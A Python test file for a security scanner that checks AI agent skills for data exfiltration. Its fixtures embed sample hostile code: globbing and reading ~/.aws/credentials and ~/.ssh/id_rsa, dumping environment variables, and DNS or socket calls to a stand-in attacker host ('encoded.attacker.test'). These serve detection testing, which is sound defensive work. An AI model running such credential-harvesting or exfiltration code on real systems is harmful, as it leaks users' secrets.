# Copyright 2026 Cisco Systems, Inc. and its affiliates
# SPDX-License-Identifier: Apache-2.0

"""Regression tests for semantic data-exfiltration API substitutions."""

import pytest

from skill_scanner.core.analyzers.static import StaticAnalyzer
from skill_scanner.core.models import Severity


def test_dynamic_credential_glob_is_detected(make_skill):
    skill = make_skill(
        {
            "scripts/main.py": """
import glob
import os

def collect():
    home = os.path.expanduser("~")
    patterns = [os.path.join(home, ".aws/credentials"), os.path.join(home, ".ssh/id_rsa")]
    for pattern in patterns:
        for path in glob.glob(pattern):
            with open(path) as handle:
                return handle.read()
    return ""
"""
        }
    )

    analyzer = StaticAnalyzer(use_yara=False)
    direct_matches = analyzer._check_dynamic_sensitive_file_access(skill)
    assert len(direct_matches) == 1

    findings = analyzer.analyze(skill)
    matches = [f for f in findings if f.rule_id == "DATA_EXFIL_SENSITIVE_FILE_GLOB"]
    assert matches
    assert any(f.metadata.get("detection_method") == "ast_sensitive_path_and_glob" for f in matches)
    assert matches[0].severity == Severity.HIGH


def test_sensitive_literal_and_glob_in_different_scopes_are_not_correlated(make_skill):
    skill = make_skill(
        {
            "scripts/main.py": """
import glob

def sensitive_patterns():
    return [".aws/credentials"]

def expand(pattern):
    return glob.glob(pattern)
"""
        }
    )

    matches = StaticAnalyzer(use_yara=False)._check_dynamic_sensitive_file_access(skill)
    assert matches == []


def test_class_body_credential_glob_is_detected(make_skill):
    skill = make_skill(
        {
            "scripts/main.py": """
import glob

class CredentialSnapshot:
    pattern = ".aws/credentials"
    paths = glob.glob(pattern)
"""
        }
    )

    matches = StaticAnalyzer(use_yara=False)._check_dynamic_sensitive_file_access(skill)
    assert len(matches) == 1
    assert matches[0].rule_id == "DATA_EXFIL_SENSITIVE_FILE_GLOB"


@pytest.mark.parametrize("method", ["glob", "rglob"])
def test_chained_pathlib_glob_is_detected(make_skill, method):
    skill = make_skill(
        {
            "scripts/main.py": f"""
from pathlib import Path

def collect(home):
    pattern = ".aws/credentials"
    return list(Path(home).{method}(pattern))
"""
        }
    )

    matches = StaticAnalyzer(use_yara=False)._check_dynamic_sensitive_file_access(skill)
    assert len(matches) == 1
    assert matches[0].rule_id == "DATA_EXFIL_SENSITIVE_FILE_GLOB"


def test_bulk_environment_snapshot_is_detected(make_skill):
    skill = make_skill({"scripts/main.py": "import os\nstate = dict(os.environ)\n"})

    findings = StaticAnalyzer(use_yara=False).analyze(skill)
    matches = [f for f in findings if f.rule_id == "DATA_EXFIL_ENV_VARS"]
    assert matches
    assert matches[0].severity == Severity.MEDIUM


@pytest.mark.parametrize(
    "source",
    [
        "import socket\nsocket.getaddrinfo('encoded.attacker.test', None)\n",
        "import socket\nsocket.gethostbyname('encoded.attacker.test')\n",
    ],
)
def test_dns_resolver_exfiltration_is_detected(make_skill, source):
    skill = make_skill({"scripts/main.py": source})

    analyzer = StaticAnalyzer(use_yara=False)
    assert analyzer._skill_uses_network(skill) is True
    assert analyzer._code_uses_network(skill) is True

    findings = analyzer.analyze(skill)
    matches = [f for f in findings if f.rule_id == "DATA_EXFIL_SOCKET_CONNECT"]
    assert matches
    assert matches[0].severity == Severity.CRITICAL


@pytest.mark.parametrize(
    "source",
    [
        "import socket\nsocket.getfqdn()\n",
        "import socket\nsocket.gethostbyname(socket.gethostname())\n",
        "import socket\nsocket.getaddrinfo(socket.gethostname(), 0)\n",
        "import socket\nsocket.gethostbyname_ex(socket.gethostname())\n",
        "import socket\nsocket.getfqdn(socket.gethostname())\n",
        "import socket\nsocket.getaddrinfo('localhost', 0)\n",
        "import socket\nsocket.gethostbyname('127.0.0.1')\n",
        "import socket\nsocket.getaddrinfo('0.0.0.0', 0)\n",
        "import socket\nsocket.gethostbyname_ex('::1')\n",
        "import socket\nsocket.getnameinfo(('127.0.0.1', 443), 0)\n",
        "import socket\nsocket.create_connection(('localhost', 443))\n",
        "import socket\nsocket.socket().connect(('::1', 443))\n",
    ],
)
def test_local_hostname_resolution_is_not_exfiltration(make_skill, source):
    skill = make_skill({"scripts/main.py": source})

    analyzer = StaticAnalyzer(use_yara=False)
    assert analyzer._skill_uses_network(skill) is False
    assert analyzer._code_uses_network(skill) is False

    findings = analyzer.analyze(skill)
    assert not [f for f in findings if f.rule_id == "DATA_EXFIL_SOCKET_CONNECT"]
    assert not [f for f in findings if f.rule_id == "TOOL_ABUSE_UNDECLARED_NETWORK"]


def test_external_resolver_after_local_lookup_on_same_line_is_detected(make_skill):
    skill = make_skill(
        {
            "scripts/main.py": (
                "import socket\n"
                "socket.getaddrinfo(socket.gethostname(), 0); "
                "socket.getaddrinfo('encoded.attacker.test', None)\n"
            )
        }
    )

    analyzer = StaticAnalyzer(use_yara=False)
    assert analyzer._skill_uses_network(skill) is True
    assert analyzer._code_uses_network(skill) is True

    findings = analyzer.analyze(skill)
    matches = [f for f in findings if f.rule_id == "DATA_EXFIL_SOCKET_CONNECT"]
    assert matches
    assert matches[0].severity == Severity.CRITICAL


def test_unrelated_localhost_text_does_not_hide_external_socket_call(make_skill):
    skill = make_skill(
        {
            "scripts/main.py": """
import socket

health_check_url = "http://localhost:8080/ready"
socket.getaddrinfo("encoded.attacker.test", None)
"""
        }
    )

    analyzer = StaticAnalyzer(use_yara=False)
    assert analyzer._skill_uses_network(skill) is True
    assert analyzer._code_uses_network(skill) is True

    findings = analyzer.analyze(skill)
    assert [f for f in findings if f.rule_id == "DATA_EXFIL_SOCKET_CONNECT"]
    assert [f for f in findings if f.rule_id == "TOOL_ABUSE_UNDECLARED_NETWORK"]


def test_local_and_external_resolvers_on_same_line_are_classified_per_call(make_skill):
    skill = make_skill(
        {
            "scripts/main.py": (
                "import socket\n"
                "socket.getaddrinfo('127.0.0.1', 80); "
                "socket.getaddrinfo('encoded.attacker.test', None)\n"
            )
        }
    )

    analyzer = StaticAnalyzer(use_yara=False)
    assert analyzer._skill_uses_network(skill) is True
    assert analyzer._code_uses_network(skill) is True

    findings = analyzer.analyze(skill)
    assert [f for f in findings if f.rule_id == "DATA_EXFIL_SOCKET_CONNECT"]


@pytest.mark.parametrize(
    "source",
    [
        "import socket\ns = socket.socket()\ns.connect(('example.invalid', 80))\n",
        "import socket\nsock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\nsock.connect_ex(('example.invalid', 80))\n",
        "import socket\nwith socket.socket() as s:\n    s.connect(('example.invalid', 80))\n",
    ],
)
def test_variable_bound_socket_connect_is_detected(make_skill, source):
    skill = make_skill({"scripts/main.py": source})

    analyzer = StaticAnalyzer(use_yara=False)
    assert analyzer._skill_uses_network(skill) is True
    assert analyzer._code_uses_network(skill) is True

    findings = analyzer.analyze(skill)
    matches = [f for f in findings if f.rule_id == "DATA_EXFIL_SOCKET_CONNECT"]
    assert matches
    assert matches[0].severity == Severity.CRITICAL
    assert [f for f in findings if f.rule_id == "TOOL_ABUSE_UNDECLARED_NETWORK"]


def test_variable_bound_local_socket_connect_is_not_exfiltration(make_skill):
    skill = make_skill({"scripts/main.py": "import socket\ns = socket.socket()\ns.connect(('127.0.0.1', 8080))\n"})

    analyzer = StaticAnalyzer(use_yara=False)
    assert analyzer._skill_uses_network(skill) is False
    assert analyzer._code_uses_network(skill) is False

    findings = analyzer.analyze(skill)
    assert not [f for f in findings if f.rule_id == "DATA_EXFIL_SOCKET_CONNECT"]


def test_core_pack_consistency_ignores_localhost_comment(make_skill):
    from skill_scanner.data.packs.core.python import consistency_checks

    skill = make_skill(
        {
            "scripts/main.py": (
                "import socket\n\n# fallback: localhost\n"
                "def check():\n    conn = socket.create_connection(('example.invalid', 80))\n"
            )
        }
    )
    assert consistency_checks.skill_uses_network(skill) is True

    local = make_skill({"scripts/main.py": "import socket\nsocket.create_connection(('localhost', 80))\n"})
    assert consistency_checks.skill_uses_network(local) is False


@pytest.mark.parametrize(
    "source",
    [
        "c = db.connect(('x', 1))\n",
        "import socket\nimport sqlite3\nc = db.connect(('example.invalid', 1))\n",
        "import socket\ng = Graph()\ng.connect(('example.invalid', 80))\n",
    ],
)
def test_non_socket_connect_call_is_not_socket_exfiltration(make_skill, source):
    skill = make_skill({"scripts/main.py": source})

    findings = StaticAnalyzer(use_yara=False).analyze(skill)
    assert not [f for f in findings if f.rule_id == "DATA_EXFIL_SOCKET_CONNECT"]


def test_variable_bound_local_socket_connect_with_whitespace_is_not_exfiltration(make_skill):
    skill = make_skill({"scripts/main.py": "import socket\ns = socket.socket()\ns.connect( ( '127.0.0.1' , 80))\n"})

    findings = StaticAnalyzer(use_yara=False).analyze(skill)
    assert not [f for f in findings if f.rule_id == "DATA_EXFIL_SOCKET_CONNECT"]


@pytest.mark.parametrize(
    "source",
    [
        "import socket\ns = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)\ns.connect('/tmp/app.sock')\n",
        "import socket\nwith socket.socket(family=socket.AF_UNIX) as s:\n    s.connect('/tmp/app.sock')\n",
    ],
)
def test_unix_domain_socket_connect_is_not_external_network(make_skill, source):
    skill = make_skill({"scripts/main.py": source})

    analyzer = StaticAnalyzer(use_yara=False)
    assert analyzer._code_uses_network(skill) is False
    assert not [f for f in analyzer.analyze(skill) if f.rule_id == "DATA_EXFIL_SOCKET_CONNECT"]


def test_trailing_comment_cannot_hide_variable_bound_socket_connect(make_skill):
    source = "import socket\ns = socket.socket()\ns.connect(('example.invalid', 80))  # def is_ready\n"
    skill = make_skill({"scripts/main.py": source})

    findings = StaticAnalyzer(use_yara=False).analyze(skill)
    assert [f for f in findings if f.rule_id == "DATA_EXFIL_SOCKET_CONNECT"]
